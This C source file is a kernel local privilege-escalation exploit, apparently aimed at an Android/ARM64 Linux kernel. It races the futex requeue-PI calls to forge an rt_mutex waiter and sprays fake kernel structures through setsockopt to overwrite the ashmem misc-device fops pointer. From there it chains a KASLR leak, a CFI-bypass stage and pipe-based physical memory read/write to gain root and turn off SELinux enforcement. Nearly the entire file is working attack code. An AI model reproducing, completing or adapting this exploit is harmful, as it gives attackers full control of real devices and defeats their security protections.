#include "common.h"
#include <netinet/in.h>
#include <time.h>

uint32_t f_wait;
uint32_t f_pi_target;
uint32_t f_pi_chain;
atomic_int waiter_ready;
atomic_int waiter_waiting;
atomic_int owner_started;
atomic_int owner_chain_done;
atomic_int route_done;
atomic_int waiter_tid;
atomic_int punch_consume_go;
atomic_int punch_consume_stop;
atomic_int consumer_calls;
atomic_int consumer_success;
atomic_int main_route_delay_usec;
atomic_int pipe_prepare_request;
atomic_int pipe_prepare_done;
int memfd_leak;
atomic_int main_stamp_hold;

#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif
#define MAIN_STAMP_WAITER_OFF 0x80
#define MAIN_STAMP_BUF_SZ 264

static int main_stamp_fd = -1;
static char main_stamp_buf[MAIN_STAMP_BUF_SZ];

static void main_stamp_build(void) {
  memset(main_stamp_buf, 0, sizeof(main_stamp_buf));
  uint64_t C = (uint64_t)data_addr(ASHMEM_MISC_FOPS);
  uint64_t *q = (uint64_t *)(main_stamp_buf + MAIN_STAMP_WAITER_OFF);
  q[0] = (uint64_t)fake_fops;   /* tree_entry.rb_parent_color = P (W1 value) */
  q[1] = 0;                     /* rb_right = NULL (simple path) */
  q[2] = C;                     /* rb_left = C: W1 target = ashmem_misc.fops slot */
  q[3] = (uint64_t)fake_fops;   /* pi_tree_entry.rb_parent_color */
  q[4] = 0;
  q[5] = C;
  q[6] = (uint64_t)text_addr(INIT_TASK);  /* waiter->task */
  q[7] = (uint64_t)text_addr(SLIDE_MIRROR_LOCK_IMAGE + 0x1000);  /* TEST D: fresh zero page mirror+0x1000 */
  q[8] = 135;                   /* waiter->prio: > fake_w0 (130) so the enqueue goes RIGHT (leftmost stays fake_w0), != task prio 139 so the walk runs */
  q[9] = 0;                     /* waiter->deadline */
}

static void main_stamp_once(void) {
  if (main_stamp_fd < 0) return;
  setsockopt(main_stamp_fd, IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP,
             main_stamp_buf, MAIN_STAMP_BUF_SZ);
}

void do_stamp_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    pr_warning("stamp route: payload missing page=%016zx lock=%016zx fops=%016zx\n",
               page_base, fake_lock, fake_fops);
    return;
  }
  main_stamp_build();
  pr_info("stamp route: TEST-D lock=%016llx\n", (unsigned long long)(uint64_t)text_addr(SLIDE_MIRROR_LOCK_IMAGE + 0x1000));
  pr_info("stamp route: P=%016llx C=%016llx task=%016llx lock=%016llx prio=135\n",
          (unsigned long long)(uint64_t)fake_fops,
          (unsigned long long)(uint64_t)data_addr(ASHMEM_MISC_FOPS),
          (unsigned long long)(uint64_t)text_addr(INIT_TASK),
          (unsigned long long)(uint64_t)fake_lock);
  main_stamp_fd = socket(AF_INET, SOCK_DGRAM, 0);
  if (main_stamp_fd < 0) {
    pr_error("stamp route: socket errno=%d\n", errno);
    return;
  }
  for (int i = 0; i < 64; i++) main_stamp_once();
  atomic_store(&main_route_delay_usec, 50000);
  char eb0[64]; memset(eb0, 0, sizeof(eb0));
  { int bf = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    if (bf >= 0) { ssize_t rn = read(bf, eb0, sizeof(eb0)-1); (void)rn; close(bf); } }
  atomic_store(&punch_consume_go, 1);
  for (int i = 0; i < 400000; i++) {
    if (atomic_load(&main_stamp_hold)) {
      __asm__ volatile("yield" ::: "memory");
      continue;
    }
    main_stamp_once();
    if (atomic_load(&consumer_calls) > 0) break;
  }
  long w = 0;
  for (; w < 20000000000L; w++) {
    if (atomic_load(&consumer_success) > 0) break;
    __asm__ volatile("yield" ::: "memory");
  }
  pr_info("stamp route: fired calls=%d success=%d spin_w=%ld\n",
          atomic_load(&consumer_calls), atomic_load(&consumer_success), w);
  { char eb1[64]; memset(eb1, 0, sizeof(eb1));
    int bf = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    if (bf >= 0) { ssize_t rn = read(bf, eb1, sizeof(eb1)-1); (void)rn; close(bf); }
    pr_info("TEST-E bootid before=[%s] after=[%s] changed=%d\n", eb0, eb1, strcmp(eb0, eb1) != 0); }
  atomic_store(&punch_consume_go, 0);
  if (atomic_load(&consumer_success) > 0) {
    if (try_cfi_stage()) {
      pr_success("stamp route: cfi stage ok\n");
    } else {
      pr_warning("stamp route: cfi stage failed step=%d errno=%d\n",
                 cfi_last_step, cfi_last_errno);
    }
  }
}

void *waiter_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  int tid = (int)syscall(SYS_gettid);
  atomic_store(&waiter_tid, tid);

  if (futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("waiter lock chain errno=%d\n", errno);
  }

  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_started)) {
    usleep(1000);
  }

  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_nsec += 50000000;  /* 50 ms, same race as slide */
  if (timeout.tv_nsec >= 1000000000) {
    timeout.tv_sec++;
    timeout.tv_nsec -= 1000000000;
  }

  atomic_store(&waiter_waiting, 1);
  errno = 0;
  long wret = futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
  pr_info("main route waiter futex ret=%ld errno=%d\n", wret, errno);

  do_stamp_fake_lock_route();
  atomic_store(&route_done, 1);

  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  while (!atomic_load(&owner_chain_done)) {
    usleep(1000);
  }
  return NULL;
}

void *owner_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  long lock_target = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (lock_target != 0) {
    pr_error("owner lock target errno=%d\n", errno);
  }

  while (!atomic_load(&waiter_ready)) {
    usleep(1000);
  }

  atomic_store(&owner_started, 1);
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&owner_chain_done, 1);

  for (;;) {
    sleep(1);
  }
}

void *consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  pin_to_core(CONSUMER_CORE);

  int seen = 0;
  int race_main = 0;
  { const char *renv = getenv("GHOSTLOCK_RACE");
    if (renv) race_main = atoi(renv); }

  while (!atomic_load(&punch_consume_stop)) {
    int seq = atomic_load(&punch_consume_go);
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      continue;
    }

    seen = seq;
    int tid = atomic_load(&waiter_tid);
    pr_info("consumer go seq=%d tid=%d\n", seq, tid);
    int calls_this_seq = 0;
    while (!atomic_load(&punch_consume_stop) &&
           atomic_load(&punch_consume_go) == seq) {
      if (atomic_load(&punch_consume_stop) ||
          atomic_load(&punch_consume_go) != seq) {
        continue;
      }
      int delay_usec = atomic_load(&main_route_delay_usec);
      if (delay_usec > 0) {
        usleep((useconds_t)delay_usec);
      }
      for (int burst = 0; burst < PSELECT_CONSUMER_BURST_CALLS; burst++) {
        if (atomic_load(&punch_consume_stop) ||
            atomic_load(&punch_consume_go) != seq) {
          break;
        }
        pr_info("consumer fire pre tid=%d\n", tid);
        int consumer_nice = PSELECT_CONSUMER_NICE;
        errno = 0;
        struct timespec ts0, ts1;
        clock_gettime(CLOCK_MONOTONIC, &ts0);
        atomic_store(&main_stamp_hold, 1);
        atomic_fetch_add(&consumer_calls, 1);
        if (!race_main) usleep(2000);
        long sched_ret = sched_setattr_tid(tid, consumer_nice);
        clock_gettime(CLOCK_MONOTONIC, &ts1);
        atomic_store(&main_stamp_hold, 0);
        long dt_us = (ts1.tv_sec - ts0.tv_sec) * 1000000L + (ts1.tv_nsec - ts0.tv_nsec) / 1000L;
        pr_info("consumer fired tid=%d nice=%d ret=%ld errno=%d dt_us=%ld\n", tid, consumer_nice, sched_ret, errno, dt_us);
        if (sched_ret == 0) {
          atomic_fetch_add(&consumer_success, 1);
        }
        calls_this_seq++;
        if (calls_this_seq >= CONSUMER_MAX_CALLS) {
          atomic_store(&punch_consume_go, 0);
          break;
        }
      }
    }
  }

  return NULL;
}

void reset_main_route_state(void) {
  f_wait = 0;
  f_pi_target = 0;
  f_pi_chain = 0;
  atomic_store(&waiter_ready, 0);
  atomic_store(&waiter_waiting, 0);
  atomic_store(&owner_started, 0);
  atomic_store(&owner_chain_done, 0);
  atomic_store(&route_done, 0);
  atomic_store(&waiter_tid, 0);
  atomic_store(&punch_consume_go, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&main_route_delay_usec, PSELECT_ENTER_DELAY_USEC);
  atomic_store(&pipe_prepare_request, 0);
  atomic_store(&pipe_prepare_done, 0);
  cfi_last_step = 0;
  cfi_last_errno = 0;
}

void run_main_route_threads(void) {
  reset_main_route_state();

  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;
  SYSCHK(pthread_create(&waiter, NULL, waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, owner_thread, NULL));
  SYSCHK(pthread_create(&consumer, NULL, consumer_thread, NULL));

  while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started)) {
    usleep(1000);
  }

  pr_info("main route threads ready waiter_waiting=%d owner_started=%d\n",
          atomic_load(&waiter_waiting), atomic_load(&owner_started));
  usleep(20000);
  errno = 0;
  long rq = futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);
  pr_info("main route requeue ret=%ld errno=%d\n", rq, errno);

  while (!atomic_load(&route_done)) {
    if (atomic_exchange(&pipe_prepare_request, 0)) {
      pipebuf_page_base = prepare_pipe_buffer_page();
      atomic_store(&pipe_prepare_done, 1);
    }
    usleep(10000);
  }
}

int run_exploit(int argc, char **argv) {
  (void)argc;
  (void)argv;

  disable_rseq_for_thread();
  set_unbuffer();
  set_limit();
  log_startup_context();
  init_ashmem_path();

  pin_to_core(CORE);
  if (!slide_leak_kernel_base()) {
    pr_error("slide kaslr leak failed\n");
    return 1;
  }

  pin_to_core(CORE);
  page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
  pr_info("page_base ready=%016zx fake_lock=%016zx\n", page_base, fake_lock);
  if (page_base) {
    uintptr_t pa = page_base - 0xffffffc000000000ULL + 0x80000000ULL;
    if ((pa >> 30) & 1) {
      pr_info("z3s rank non-main base=%016zx pa=%016zx - skip attempt\n", page_base, pa);
      return 3;
    }
  }

  run_main_route_threads();

  pr_success("pipe-physrw-summary pid=%d done=%d root=%d kaslr=%d base=%016zx slide=%016zx\n",
             getpid(), atomic_load(&cfi_stage_done), root_child_done,
             kaslr_done, kaslr_base, kaslr_slide);
  pr_success("pipe physrw pid=%d done=%d root=%d kaslr=%d read_ok=%d "
             "write_ok=%d rw64=%d/%d uid=%u->%u sid=%u/%u->%u/%u "
             "selinux=%u->%u setgid=%d setuid=%d setenforce=%d/%d\n",
             getpid(), atomic_load(&cfi_stage_done), root_child_done, kaslr_done,
             physrw_read_ok, physrw_write_ok, physrw_read64_ok, physrw_write64_ok,
             root_uid_before, root_uid_after, cred_sid_before, real_cred_sid_before,
             cred_sid_after, real_cred_sid_after, selinux_before, selinux_after,
             setgid_ret, setuid_ret, setenforce_ret, setenforce_errno);
  if (pipe_prepare_child > 0) {
    SYSCHK(kill(pipe_prepare_child, SIGKILL));
    SYSCHK(waitpid(pipe_prepare_child, NULL, 0));
  }
  sleep(5);
  return 0;
}
